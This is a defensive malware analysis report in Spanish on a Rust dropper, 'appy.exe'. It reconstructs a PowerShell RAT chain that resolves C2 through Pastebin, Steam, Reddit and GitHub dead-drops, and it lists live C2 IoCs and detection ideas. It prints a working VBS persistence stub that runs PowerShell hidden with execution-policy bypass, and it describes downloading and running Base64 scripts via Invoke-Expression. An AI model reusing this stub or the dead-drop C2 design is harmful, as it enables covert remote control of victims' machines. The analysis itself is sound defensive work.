# Recuperación estática de la etapa WinDate32/WinMainTELE en `appy.exe` Rust

**Fecha:** 2026-12-17  
**Clasificación:** análisis defensivo estático + correlación dinámica de laboratorio  
**Muestra fuente:** `malware_samples/rust_executables/appy.exe`  
**SHA256 muestra:** `e5c606aebddf2f6f52d66c1667cd1790ca89e7d49ce206422a8d2375c3d7d176`

## 1. Resultado ejecutivo

La brecha de segunda etapa observada en F22-F27 puede cerrarse parcialmente sin repetir la ejecución dinámica: el `appy.exe` Rust de 719 KB ya preservado en el corpus contiene embebido el script PowerShell completo que materializa la persistencia `WinDate32`/`WinMainTELE.vbs`.

La cadena reconstruida es:

```text
rodendron.vbs
  -> descarga Windows Compatibility Agent.exe desde boycots563/wlt56
  -> Windows Compatibility Agent.exe actúa como downloader/reinstalador
  -> appy.exe Rust del repo GitHub
  -> C:\ProgramData\WinDate32\script.ps1
  -> C:\ProgramData\WinDate32\WinMainTELE.vbs
  -> tarea "Runtime Management Agent" ejecuta WinMainTELE.vbs en logon
```

`rodendron.vbs` no crea `WinMainTELE.vbs`. Solo crea la tarea que lo invocará. Por eso la tarea observada en Sysmon/F27 es evidencia de intención/persistencia planificada, no de existencia del archivo.

## 2. Extracción técnica

En `appy.exe` Rust se localizó un blob base64 contiguo:

| propiedad | valor |
|---|---|
| offset inicial | `0x73c10` |
| offset final exclusivo | `0x77c24` |
| longitud base64 | 16.404 bytes |
| SHA256 base64 | `04d7dc03951501985a7f0965d8c41b075f1c1cd3740052dea0d70d0425c6330f` |
| decodificado | texto PowerShell codificado como UTF-16LE |
| longitud decodificada | 12.302 bytes / 6.151 caracteres |
| SHA256 bytes UTF-16LE | `c2b3088c708d8c27e20bd4ef136e67133fdaaab11956de0332e7e182c103a8d6` |
| SHA256 texto UTF-8 canonicalizado | `b4c483ae6812b93f59a72e78156c74ca817f73fad8817a31ca70f8d9c0ab6858` |

Artefactos preservados en `derived/lab/dyn/f27-systemsp/`:

- `appy-script.ps1.utf16le.bin` — bytes decodificados exactos.
- `appy-script.ps1` — texto canonicalizado UTF-8.
- `appy-embedded-shift0.ps1.txt` — salida inicial de carving.
- `WinMainTELE-reconstructed.vbs` — stub reconstruido, no carving exacto.

Las cadenas contiguas en `.rdata` muestran los componentes separados por el compilador:

```text
C:\ProgramData\WinDate32
script.ps1
WinMainTELE.vbs
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File ...
wscript.exe
//B
```

La reconstrucción de máxima probabilidad del stub es:

```vbscript
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File ""C:\ProgramData\WinDate32\script.ps1""", 0, False
```

SHA256 del stub reconstruido: `a2d8372fe3bd6c5a7d1cc114bd08b1eb5fda6c0d3351764ce49cd3b0ce2befde`.

Caveat forense: las constantes Rust aparecen fusionadas en `.rdata` y los huecos de formato no conservan el literal `{}`; por tanto el contenido funcional del stub es de confianza alta, pero el fichero reconstruido no debe tratarse como copia byte-exacta del artefacto que habría escrito la muestra.

## 3. Capacidades del PowerShell recuperado

El script implementa un cliente RAT modular sencillo:

1. **Resolución de C2 por dead-drops públicos**, probando secuencialmente:
   - `https://pastebin.com/raw/E36WULax`
   - `https://steamcommunity.com/profiles/76561198706468067/`
   - `https://www.reddit.com/user/ShotPapaya2748/comments/1tbz8xa/s.json`
   - `https://raw.githubusercontent.com/dizos4523/duk452dukekin/refs/heads/main/New%20Text%20Document.txt`
2. Extrae el primer patrón `IPv4:puerto` con regex y lo cachea en `settings.txt` junto al script.
3. Desactiva validación de certificados mediante `System.Net.ICertificatePolicy` y habilita explícitamente `Tls, Tls11, Tls12, Ssl3`.
4. Obtiene geolocalización aproximada desde `http://ip-api.com/json`.
5. Recopila UUID hardware, hostname, fecha, país, latitud y longitud.
6. Calcula `base64(UUID)` y lo usa como identificador de cliente en la ruta:
   - `POST https://<ip:puerto>/api/client/<base64_uuid>` para registro inicial;
   - `GET https://<ip:puerto>/api/client/<base64_uuid>` para polling.
7. Si la respuesta contiene `new_run`/`scripts` o `auto_load_script`, decodifica cada script Base64 y lo ejecuta con `Invoke-Expression`.
8. Entra en bucle infinito de polling cada `$ping_timer` segundos, inicialmente 15.

El diseño es un canal C2 HTTPS mutable: la infraestructura real no está hardcodeada en el binario; los dead-drops permiten rotar IP/puerto sin recompilar.

## 4. OSINT/dead-drop comprobado el 2026-12-17

Consulta pasiva de contenido público, sin contactar el C2 resuelto:

| dead-drop | estado | contenido observado |
|---|---|---|
| Pastebin `E36WULax` | activo | `194.59.30.238:4782` |
| Steam profile `76561198706468067` | activo | `194.59.30.238:4782` visible en la página |
| Reddit `ShotPapaya2748` | HTTP 403 desde la consulta automatizada | sin verificación de contenido |
| GitHub `dizos4523/duk452dukekin` | activo | `194.59.30.238:4782` |

Tres fuentes independientes coinciden en el mismo endpoint. Esto aumenta la confianza de que `194.59.30.238:4782` es el C2 vigente al momento de consulta. No se realizó conexión ni sondeo al endpoint C2.

## 5. Correlación con la corrida pristine F27

La evidencia Sysmon de F27 muestra:

- `rec=545401`: `rodendron.vbs /elevated` lanza `Invoke-WebRequest` hacia `https://github.com/boycots563/wlt56/raw/main/Windows%20Compatibility%20Agent.exe`.
- El proceso PowerShell PID 4412 consulta DNS `github.com` a las 21:46:45 y termina a las 21:46:48.
- No aparece creación de `C:\Users\analyst\AppData\Local\Temp\Windows Compatibility Agent.exe` ni de `C:\ProgramData\WinDate32\*`.
- La cobertura Sysmon sí registraba otros ficheros en `%TEMP%` durante la misma ventana, incluidos `__PSScriptPolicyTest_*.ps1` del propio PID 4412; la ausencia del EXE por tanto no es un hueco obvio de configuración.
- `infra_hits.log` no registra petición HTTP/HTTPS aplicativa contra la ruta GitHub.
- `rec=582719`: se crea la tarea `Runtime Management Agent` apuntando a `C:\ProgramData\WinDate32\WinMainTELE.vbs`, aunque el archivo no exista todavía.

Conclusión dinámica: en F27 la segunda etapa no llegó a materializarse. La persistencia quedó registrada de forma anticipada/especulativa, como está programado en `rodendron.vbs`.

## 6. Causa probable del fallo de descarga en laboratorio

La infraestructura ya contenía:

- certificado `github.com.crt` firmado por `fakenet-static-ca`;
- `Windows_Compatibility_Agent.exe` en `infra/data`;
- lógica de respuesta para Windows Compatibility Agent en el servidor.

El fallo más plausible no era ausencia de payload/ruta, sino **confianza TLS del lado guest**: el certificado GitHub falso no encadena a una raíz de confianza de Windows salvo que `fakenet_static_ca.crt` se instale explícitamente en el almacén Trusted Root. No hay evidencia de esa instalación en el staging F27. El binario de infra usado además no incorporaba el logging posterior `TLS-HANDSHAKE-FAIL`, por lo que la telemetría no permite distinguir de forma exacta entre fallo antes de conexión, handshake TLS o validación Schannel tras handshake.

Consecuencia para futura corrida F28:

1. instalar `fakenet_static_ca.crt` en Trusted Root del guest durante preparación;
2. reconstruir/replegar el servidor con logging `TLS-HANDSHAKE-FAIL`;
3. conservar telemetría Sysmon EID3/EID11/EID22 y `infra_hits.log`;
4. no modificar `rodendron.vbs` ni el malware: la confianza CA es cambio ambiental de harness equivalente a disponer de una CA controlada por la red.

## 7. IoCs nuevos o precisados

| tipo | valor | contexto |
|---|---|---|
| IP:puerto C2 | `194.59.30.238:4782` | endpoint repetido en dead-drops activos; no sondeado |
| dominio/ruta | `pastebin.com/raw/E36WULax` | dead-drop C2 PowerShell |
| dominio/ruta | `steamcommunity.com/profiles/76561198706468067/` | dead-drop C2 PowerShell |
| dominio/ruta | `www.reddit.com/user/ShotPapaya2748/comments/1tbz8xa/s.json` | dead-drop C2 PowerShell |
| dominio/ruta | `raw.githubusercontent.com/dizos4523/duk452dukekin/refs/heads/main/New%20Text%20Document.txt` | dead-drop C2 PowerShell |
| ruta | `C:\ProgramData\WinDate32\script.ps1` | script PowerShell materializado por `appy.exe` Rust |
| ruta | `C:\ProgramData\WinDate32\WinMainTELE.vbs` | launcher VBS persistido por tarea |
| ruta | `C:\ProgramData\WinDate32\settings.txt` | cache de endpoint C2 |
| tarea | `Runtime Management Agent` | persistencia on-logon con delay 2 min |
| nombre proceso esperado | `Service Runtime Management Agent.exe` | exclusión Defender relacionada |
| hash | `b4c483ae6812b93f59a72e78156c74ca817f73fad8817a31ca70f8d9c0ab6858` | `script.ps1` canonicalizado UTF-8 |
| hash | `c2b3088c708d8c27e20bd4ef136e67133fdaaab11956de0332e7e182c103a8d6` | bytes UTF-16LE decodificados exactos |

## 8. Oportunidades de detección

Prioridad alta:

- creación de `%ProgramData%\WinDate32\script.ps1` o `WinMainTELE.vbs`;
- tarea `Runtime Management Agent` ejecutando `wscript.exe` sobre `WinMainTELE.vbs`;
- PowerShell con `-WindowStyle Hidden` y `-File` apuntando a `WinDate32`;
- uso de `Invoke-Expression` sobre contenido Base64 descargado;
- acceso sucesivo a múltiples dead-drops Pastebin/Steam/Reddit/GitHub seguido de HTTPS hacia IP literal;
- escritura de `settings.txt` en `%ProgramData%\WinDate32`;
- PowerShell estableciendo `CertificatePolicy`/`ICertificatePolicy` o desactivando validación TLS.

## 9. Limitaciones

- El archivo `WinMainTELE.vbs` reconstruido no es byte-exacto; sí es funcionalmente consistente con las cadenas embebidas.
- El script PowerShell se recuperó estáticamente del `appy.exe` ya preservado, no de una ejecución F27.
- No se ha observado todavía en laboratorio el flujo C2 posterior a `194.59.30.238:4782` ni los módulos Base64 servidos por `/api/client/<id>`.
- No se contactó el C2; cualquier sondeo activo queda fuera de alcance y no es necesario para las detecciones.
